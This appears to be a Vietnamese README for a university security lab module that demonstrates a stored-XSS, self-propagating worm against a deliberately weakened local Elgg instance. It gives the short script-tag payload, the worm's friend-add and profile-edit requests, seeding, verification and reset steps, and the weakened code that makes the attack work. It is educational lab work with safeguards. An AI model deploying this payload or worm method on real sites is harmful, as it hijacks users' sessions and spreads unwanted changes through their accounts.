# Worm live (opt-in) — Stored XSS + Self-Propagation trên baseline :8081

Module này hiện thực hóa đúng yêu cầu bài tập trên **lab Elgg 3.3.3 của chính dự án**
(`http://elgg-lab.test:8081`), thay vì môi trường `www.seed-server.com` cũ trong
`attacks/`. Đây là module **opt-in**: không nằm trong `docker-compose.yml` gốc, không
đụng tới stack defense `:8082`, và chỉ phục vụ file `.js` trên loopback.

> ⚠️ **Chỉ dùng trong lab cục bộ do nhóm tự dựng.** Không chạy với bất kỳ hệ thống
> thật nào, không đổi `LAB_HOST` sang tên miền khác. File `worm.js` có guard cứng:
> nếu hostname không phải `elgg-lab.test` thì dừng ngay, không đọc token, không gửi request.
>
> 📹 Kịch bản quay video chi tiết (từng cảnh, lời thoại, lệnh, xử lý sự cố): [DEMO_SCRIPT.md](DEMO_SCRIPT.md).

## 1. Đối chiếu yêu cầu bài tập

| Yêu cầu của đề | Module này | Ghi chú |
| --- | --- | --- |
| Khai thác Stored XSS trên trường **Brief Description** | ✅ | Payload nằm đúng `briefdescription`; baseline đã tắt `filter_tags()` và `output/text` xuất thẳng |
| Bypass giới hạn **250 ký tự** | ✅ | Form baseline có `maxlength=250` (`image_www/elgg/profile_edit.php`); payload **53 ký tự**: `<script src="http://127.0.0.1:8000/worm.js"></script>` |
| Dựng web server host file `.js` | ✅ | `python -m http.server 8000 --bind 127.0.0.1` (cách 1) hoặc container nginx (cách 2) |
| File `.js` tự kết bạn với tài khoản tấn công | ✅ | `GET /action/friends/add?friend=<GUID>` |
| File `.js` chép payload vào Brief Description nạn nhân | ✅ | `POST /action/profile/edit` với `briefdescription` |
| File `.js` đổi About me thành “Tài khoản này đã bị Hack bởi `<MSV>`” | ✅ | Cùng action, trường `description`; **About me chỉ là đích, không phải vector chèn** |
| Kiểm chứng end-to-end | ✅ | [`tools/browser_check.mjs`](tools/browser_check.mjs) (Chrome headless + CDP): đã chạy 2026-12-01, cả 2 nạn nhân nhận `worm.js` 200, About me đổi, Brief chứa payload, kết bạn attacker |
| Video thuyết minh 4 bước | 📋 | Kịch bản ở mục 6.2 |

Điểm quan trọng của đề: **Brief Description là vector duy nhất**; About me chỉ bị
ghi đè bởi worm. Module giữ đúng ranh giới này.

## 2. Kiến trúc luồng tấn công

```text
[Windows host]
 ├─ Docker: xss-lab-proxy → xss-lab-web (Elgg 3.3.3) → xss-lab-db
 │           http://elgg-lab.test:8081
 ├─ Web server "bên ngoài" (chỉ loopback)
 │           http://127.0.0.1:8000/worm.js
 │           (python -m http.server  HOẶC  container xss-worm-live)
 └─ tools/seed.py  → đăng nhập student_one, ghi payload vào Brief Description

Trình duyệt nạn nhân:
 profile/student_one  (chứa <script src="http://127.0.0.1:8000/worm.js">)
        │  tải worm.js từ origin khác (không bị CORS chặn với thẻ script)
        ▼
 worm.js chạy trong origin elgg-lab.test, dùng cookie phiên + __elgg_token của nạn nhân
        ├─ (a) GET  /action/friends/add?friend=56          → kết bạn với student_one
        ├─ (b) POST /action/profile/edit briefdescription  → payload lan sang hồ sơ nạn nhân
        └─ (c) POST /action/profile/edit description        → "Tài khoản này đã bị Hack bởi 23001913"
        ▼
 hồ sơ nạn nhân thành điểm phát tán mới → người xem tiếp theo bị lây (tự lan truyền)
```

## 3. Tài khoản lab và GUID

| GUID | Username | Vai trò trong demo |
| --- | --- | --- |
| 56 | `student_one` | **Tài khoản tấn công / nguồn phát tán** |
| 57 | `student_two` | Nạn nhân 1 → mắt xích lan thứ 2 |
| 58 | `reviewer` | Nạn nhân 2 |
| 59 | `observer` | Nạn nhân 3 |
| 49 | `lab_admin` | Không dùng (mật khẩu admin riêng) |

Mật khẩu: bốn tài khoản không-admin dùng **cùng một mật khẩu thử nghiệm** do nhóm đặt
trong `.env` (`ELGG_LAB_PASSWORD_HASH`). Module không lưu mật khẩu; truyền qua
`$env:LAB_PASSWORD`.

Nếu muốn đổi tài khoản tấn công hoặc MSV: sửa các hằng `LAB_HOST`, `ATTACKER_GUID`,
`MSV`, `WORM_URL` ở đầu `worm_payload/worm.js`. Bộ tool đọc lại chính các hằng này
nên không phải sửa chỗ thứ hai.

## 4. Điều kiện tiên quyết

1. Baseline đang chạy: `docker compose up -d` (tại thư mục repository), DB `healthy`.
2. `C:\Windows\System32\drivers\etc\hosts` có dòng (PowerShell **Run as Administrator**):
   ```text
   127.0.0.1 elgg-lab.test
   ```
3. Python 3 + `requests`:
   ```powershell
   python -c "import requests; print('OK')"
   ```
4. Đã biết mật khẩu thử nghiệm của bốn tài khoản không-admin.
5. Nếu vừa cập nhật code (đặc biệt `image_www/elgg/profile_edit.php`), rebuild baseline:
   ```powershell
   docker compose build web
   docker compose up -d
   ```
6. (Tùy chọn) Node >= 22 + Chrome/Edge nếu dùng kiểm chứng tự động:
   ```powershell
   node --version
   ```

Kiểm tra nhanh baseline:
```powershell
curl.exe -s -o NUL -w "%{http_code}`n" http://elgg-lab.test:8081/
```
Kết quả đúng: `200`.

## 5. Chạy web server chứa `worm.js`

### Cách 1 — Python HTTP server (đúng gợi ý của đề, khuyến nghị khi quay video)

Mở **terminal riêng, giữ nguyên trong suốt demo**:

```powershell
cd D:\Workplace\XSS-WORM-ATMT\experiments\worm_live\worm_payload
python -m http.server 8000 --bind 127.0.0.1
```

- `--bind 127.0.0.1`: chỉ máy này truy cập được, không lộ ra LAN.
- Thư mục chỉ có `worm.js`, nên không lộ source tool.

Kiểm tra (terminal khác):
```powershell
curl.exe -s -o NUL -w "%{http_code}`n" http://127.0.0.1:8000/worm.js
curl.exe -s -o NUL -w "%{http_code}`n" http://127.0.0.1:8000/
```
Kết quả: `200` cho `worm.js`, `404` hoặc danh sách rỗng cho `/`.

> Dùng `127.0.0.1` (không dùng `localhost`) trong payload để tránh Chrome phân giải
> `localhost` sang IPv6 `::1` khi server chỉ bind IPv4.

### Cách 2 — Container nginx (nếu muốn mọi thứ trong Docker)

```powershell
cd D:\Workplace\XSS-WORM-ATMT
docker compose -f experiments/worm_live/compose.worm.yml up -d
curl.exe -s -o NUL -w "%{http_code}`n" http://127.0.0.1:8000/worm.js
```

Dừng: `docker compose -f experiments/worm_live/compose.worm.yml down`.

Container chỉ phục vụ đúng `/worm.js` (mọi đường dẫn khác trả 404) và publish loopback.

## 6. Cài payload và demo

### 6.1. Cài payload vào hồ sơ tài khoản tấn công

```powershell
cd D:\Workplace\XSS-WORM-ATMT
$env:LAB_PASSWORD = "<mật khẩu thử nghiệm>"
python experiments/worm_live/tools/seed.py
```

Kết quả đúng:
```text
[=] Payload    : 53 / 250 ký tự
[=] Nội dung   : <script src="http://127.0.0.1:8000/worm.js"></script>
[+] Đã gửi action profile/edit (chỉ đổi Brief Description).
[=] Brief Description chứa payload : CÓ
[=] About me của tài khoản tấn công : KHÔNG (đúng: KHÔNG bị đổi)
```

Chỉ kiểm tra lại (không ghi): `python experiments/worm_live/tools/seed.py --check`.

### 6.2. Kịch bản 4 cảnh quay

Tất cả thao tác trình duyệt tại `http://elgg-lab.test:8081/`. Trước mỗi cảnh bấm
**Ctrl + F5** (hard refresh) để tránh cache.

**Cảnh 1 — Chứng minh giới hạn 250 ký tự và payload rút gọn**
1. Đăng nhập `student_one` → **Edit profile** → chỉ vào ô **Brief Description**
   (giới hạn 250 ký tự) và nói: không đủ chỗ cho worm self-contained.
2. Chỉ payload 53 ký tự: chỉ là thẻ `<script src=...>` trỏ file ngoài.
3. **Ctrl + U** (view source) hồ sơ `student_one`, Ctrl+F `worm.js` → thấy thẻ script
   nằm nguyên trong HTML response.

**Cảnh 2 — Web server chứa worm**
1. Chỉ terminal `python -m http.server 8000 --bind 127.0.0.1`.
2. Mở `http://127.0.0.1:8000/worm.js` → trình bày nội dung file (3 hành động a/b/c).
3. Nói rõ đây là web server **bên ngoài** origin Elgg; trình duyệt nạn nhân tự tải file.

**Cảnh 3 — Kích hoạt trên nạn nhân 1**
1. Đăng xuất `student_one`, đăng nhập `student_two`.
2. Mở **F12 → Network**, tích **Disable cache**.
3. Mở `http://elgg-lab.test:8081/profile/student_one` → **Ctrl + F5**.
4. Trong Network thấy `worm.js` **200** → chụp.
5. Chờ 2–3 giây, F5:
   - About me của `student_two` = *“Tài khoản này đã bị Hack bởi 23001913”*.
   - **More → Friends**: có **Student One** (tự kết bạn ngoài ý muốn).
   - Brief Description của `student_two` chứa payload → hồ sơ này thành điểm phát tán mới.

**Cảnh 4 — Tự lan truyền (mắt xích thứ 2)**
1. Đăng xuất `student_two`, đăng nhập `reviewer`.
2. Mở hồ sơ **`http://elgg-lab.test:8081/profile/student_two`** (không mở hồ sơ student_one).
3. Chờ 2–3 giây, F5 → `reviewer` cũng bị đổi About me, kết bạn Student One, Brief Description chứa payload.
4. Chốt bằng `verify.py --db` (mục 7.2) để thấy dữ liệu thô.

## 7. Xác minh

### 7.1. Tự động bằng Chrome headless (không cần npm)

Yêu cầu: Node >= 22 và Chrome/Edge có sẵn. Tool tự mở Chrome headless, đăng nhập
`student_two` rồi `reviewer`, bắt request `worm.js`, và đọc lại hồ sơ:

```powershell
$env:LAB_PASSWORD = "<mật khẩu lab>"
node experiments/worm_live/tools/browser_check.mjs
```

Kết quả đúng có `"ok": true` và mỗi nạn nhân có `wormLoaded`, `aboutMeHacked`,
`briefHasPayload`, `friendOfAttacker` đều `true`. Tool **sẽ lây 2 tài khoản**;
chạy `reset.py` sau khi kiểm tra.

### 7.2. HTTP + MySQL

```powershell
python experiments/worm_live/tools/verify.py
python experiments/worm_live/tools/verify.py --db
```

Ví dụ sau khi lây 2 nạn nhân:
```text
Tài khoản    Brief = payload    About me bị đổi    Kết bạn attacker
----------------------------------------------------------------------
student_one  CÓ                 KHÔNG               -
student_two  CÓ                 CÓ                  CÓ
reviewer     CÓ                 CÓ                  CÓ
observer     KHÔNG              KHÔNG               KHÔNG
```

`--db` in thêm annotation `profile:briefdescription` / `profile:description` và quan hệ
`friend` từ MySQL trong container `xss-lab-db`.

### 7.3. Kết quả chạy thử ngày 2026-12-01

```text
ok: true
student_two: wormLoaded=200, aboutMeHacked=true, briefHasPayload=true, friendOfAttacker=true
reviewer:    wormLoaded=200, aboutMeHacked=true, briefHasPayload=true, friendOfAttacker=true
```

Sau đó `reset.py` đưa cả bốn hồ sơ về sạch và `seed.py` để lại trạng thái demo
(attacker có payload, nạn nhân sạch).

## 8. Khôi phục sau demo

```powershell
python experiments/worm_live/tools/reset.py
python experiments/worm_live/tools/verify.py
```

Tool đăng nhập từng tài khoản, đặt lại Brief Description theo giá trị seed, xóa About me
và xóa quan hệ bạn bè với tài khoản tấn công. **Không** xóa volume, không reset DB.

- Chỉ khôi phục một tài khoản: `--only student_two`.
- Nếu nhóm đã đổi Brief Description trước demo, sửa `SEED_BRIEF` trong
  `tools/lab_config.py` cho khớp.
- Nếu giao diện còn hiện dữ liệu cũ: xóa cache Elgg (xem mục 10).

## 9. Vì sao worm hoạt động trên baseline này

- `image_www/elgg/input.php`: `filter_tags()` bị thay bằng `return $var` → action
  `profile/edit` nhận nguyên `<script ...>`.
- `image_www/elgg/profile_edit.php`: form baseline thêm `maxlength="250"` cho Brief
  Description, đúng tiền đề giới hạn độ dài của bài giảng.
- `image_www/elgg/text.php`: `output/text` echo thẳng giá trị → HTML response chứa thẻ script.
- Baseline không gửi CSP header → trình duyệt tải và chạy script từ `127.0.0.1:8000`.
- Elgg 3.3.3 vẫn cung cấp `elgg.session.user`, `elgg.security.token` và các action
  `/action/profile/edit`, `/action/friends/add`; worm dùng đúng các API này.
- `worm.js` chờ `elgg` sẵn sàng (poll 50 ms, tối đa 10 s) vì `elgg.js` nằm cuối trang.
- Guard `window.__wormRan` tránh 2 POST đua nhau khi payload xuất hiện nhiều lần trên một trang.

## 10. Xử lý sự cố

| Hiện tượng | Nguyên nhân / cách xử lý |
| --- | --- |
| `worm.js` tải 200 nhưng không có hiệu ứng | Chờ 2–3 s rồi F5; kiểm tra `elgg` đã nạp; xem Console có lỗi không; đảm bảo server 8000 còn chạy |
| Không thấy `worm.js` trong Network | Payload chưa vào profile (`seed.py`), server 8000 tắt, hoặc sai thư mục server |
| About me có nhãn nhưng trống | Hai POST đua nhau tạo annotation trùng; chạy `reset.py` rồi demo lại |
| Trang hiện dữ liệu cũ | Ctrl + F5; xóa cache Elgg: `docker exec xss-lab-web sh -lc "rm -rf /var/elgg-data/caches/stash"` rồi `docker restart xss-lab-web` |
| `403`/`404` khi mở `elgg-lab.test:8081` | Thiếu dòng hosts, hoặc baseline chưa chạy (`docker compose ps`) |
| Đăng nhập seed thất bại | `LAB_PASSWORD` không khớp hash trong `.env`, hoặc container DB được tạo từ volume cũ |

## 11. Giới hạn và đạo đức

- Module **chỉ dành cho baseline** `:8081`. Stack defense `:8082` có CSP
  `script-src 'self'` nên chặn script từ `127.0.0.1:8000`; đây là điểm so sánh, không
  phải mục tiêu của module.
- Không có exfiltration, không đọc cookie, không gửi dữ liệu ra ngoài: worm chỉ gọi
  action cùng origin của Elgg.
- Guard hostname khiến file vô hại ngoài lab; đừng bỏ guard khi quay video.
- Chỉ dùng dữ liệu giả lập; không quay mật khẩu, token, `.env` hoặc cookie.
- Xóa/khôi phục dữ liệu sau demo bằng `reset.py`; không dùng `docker compose down -v`
  khi muốn giữ dữ liệu.
